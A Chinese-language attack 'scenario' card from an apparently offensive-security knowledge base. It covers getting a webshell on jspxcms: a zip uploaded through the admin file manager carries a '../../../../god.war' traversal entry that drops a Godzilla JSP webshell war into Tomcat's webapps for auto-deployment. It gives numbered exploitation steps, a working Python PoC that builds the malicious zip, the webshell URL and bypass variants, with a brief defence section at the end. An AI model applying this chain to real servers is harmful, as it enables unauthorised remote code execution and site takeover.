---
id: web-generic-file-upload-jspxcms-filemanager-zip-slip-war-webapps-getshell
title: jspxcms 后台文件管理压缩包上传自动解压 + zip 条目目录穿越把 war 写入 Tomcat webapps 自动部署 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: jspxcms-filemanager-archive-zip-slip-war-deploy
aliases:
- jspxcms getshell
- jspxcms 后台压缩包上传
- jspxcms 文件管理目录穿越
- zip slip 写 war
- god.war 哥斯拉马
- test.zip 目录穿越
- Tomcat webapps 自动部署 war
tags:
- jspxcms
- java
- cms
- file-upload
- zip-slip
- war
- tomcat
- getshell
- godzilla
- archive-extract
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V820
  verified_at: '2026-11-15T15:47:12+08:00'
  notes: 已对照原文全文与 61 张本地图+9 张 xzfile 外链图（带 Referer 下载）核对：zip 条目 ../../../../god.war 打包（图31）、后台文件管理上传自动解压描述（引文图24，另一脚本为 ../../shell.war）、god/god.jsp 哥斯拉连接执行命令（图33）均吻合；上传成功页截图（图32）为空白，自动解压机制依据原文引用的 xz 文章文字与截图，故 confidence medium 保留。文章未给 jspxcms 受影响版本，不设 affected_versions。
---

## 一句话结论

jspxcms 后台「文件管理」的压缩包上传会在服务端自动解压，且解压时未校验 zip 内每个 entry 的名称；把恶意 war 以 `../../../../god.war` 这类相对路径作为 zip 条目打包上传，解压时 war 被写到 Tomcat 的 webapps 目录，Tomcat 热部署该 war 后访问其中的哥斯拉 JSP 马即可执行命令。

## 原理

- **上传即解压**：后台文件管理的压缩包上传接口在收到 zip 后直接解压到上传目录，不要求管理员显式触发解压。
- **zip slip（压缩包条目路径穿越）**：解压实现用 `new File(解压目录, entry.getName())` 拼接输出路径，未对 entry 名做 canonical path / `..` 校验。zip 条目名允许包含 `../`，攻击者可在压缩包内部把文件写到解压目录之外任意相对位置，而 zip 文件本身的名字与扩展名完全正常，绕开对上传文件名的检查。
- **war 不在拦截范围**：限制通常针对 `.jsp` 等可解析后缀，而 war 只是作为 zip 内部的一个普通条目，上传阶段看不到它；war 本身还会被打包进外层 zip，双重隐藏。
- **Tomcat 自动部署**：Tomcat 默认开启 autoDeploy/unpackWARs，监听 webapps 目录；一旦出现 `god.war` 就自动解包为 `god/` 上下文并加载其中的 JSP，访问 `/<war名>/<jsp名>` 即进入 webshell。
- **为什么成立**：整个链路只依赖「后台压缩包上传 + 解压目录可相对到达 webapps」两个条件；条目路径穿越把「只能写上传目录」变成「可写 webapps」，Tomcat 的自动部署机制再把「写文件」自动转化为「代码执行」。

## 触发条件

- 已有 jspxcms 管理员后台权限（管理员口令可来自数据库哈希离线破解、弱口令等）。
- 后台文件管理存在压缩包上传且服务端自动解压功能。
- 目标以 war/目录形式部署在 Tomcat（或其他自动部署 war 的容器），webapps 目录可写，且上传解压目录到 webapps 的相对层级可用若干个 `../` 跨越。
- 解压实现未做 canonical 校验（zip slip 成立）；Windows 下 `../` 与 `..\` 均可能被 `File` 解析为分隔符。

## 利用步骤

1. 登录 jspxcms 后台，进入文件管理，确认压缩包上传与自动解压可用。
2. 用哥斯拉生成 JSP 马，用 JDK 的 `jar` 把 JSP 打成 war（如 `jar -cf god.war god.jsp`）。
3. 写脚本把 war 作为 zip 条目塞进 `test.zip`，条目名用相对路径（原文 Windows 环境用 `../../../../god.war`，层级按上传目录到 webapps 的实际深度调整；另一份脚本用 `../../shell.war`）。
4. 在后台上传 `test.zip`；服务端自动解压，war 被写到 Tomcat webapps。
5. Tomcat 检测到新 war 自动部署；访问 `/<war名>/<jsp名>`（如 `/god/god.jsp`），用哥斯拉连接执行命令。

## PoC

```python
import zipfile

with open("god.war", "rb") as f:
    data = f.read()

with zipfile.ZipFile("test.zip", "w", zipfile.ZIP_DEFLATED) as z:
    # 路径层数按“上传解压目录 -> Tomcat webapps”的实际相对深度调整
    z.writestr("../../../../god.war", data)
```

上传 `test.zip` 后请求 `http://target/god/god.jsp`，以哥斯拉（Godzilla）连接该 JSP 马执行命令。

## 变体与关联

- 与 MCMS unZip 模式同属「压缩包条目穿越 + war 落 webapps + Tomcat 自动部署」，但入口与产品不同：MCMS 是模板 unZip 接口只检查参数 `fileUrl`，本卡是 jspxcms 后台文件管理上传后自动解压；war 条目层数、触发方式与 PoC 均不同。
- zip 条目可用 `..\..\..\`（Windows 反斜杠）、`../` 或混合分隔符；若目标为 Linux + Tomcat，需要用 `/` 并按目录深度调整。
- war 内可放哥斯拉、冰蝎或普通命令马；war 名决定 context path。
- 同类原语还包括 Ant ZipSlip（`./../../` 绕过 startsWith 检查）等，可组合用于其他 CMS 的压缩包上传点。

## 检测与防御

- 解压前对每个 entry 做 canonical path 校验，确保目标路径仍在解压目录内（checkSlip 类）；拒绝含 `..`、绝对路径、盘符与异常分隔符的条目名。
- 上传黑名单补充 war/jar 等可部署包，且同时检查压缩包内部条目。
- Tomcat 关闭不必要的 autoDeploy/unpackWARs，或将 webapps 移出 Web 进程可写范围；后台文件管理目录与 webapps 隔离。
- 后台文件管理权限最小化；监控 webapps 下新增 war 目录与 JSP 文件、异常哥斯拉/冰蝎流量特征。
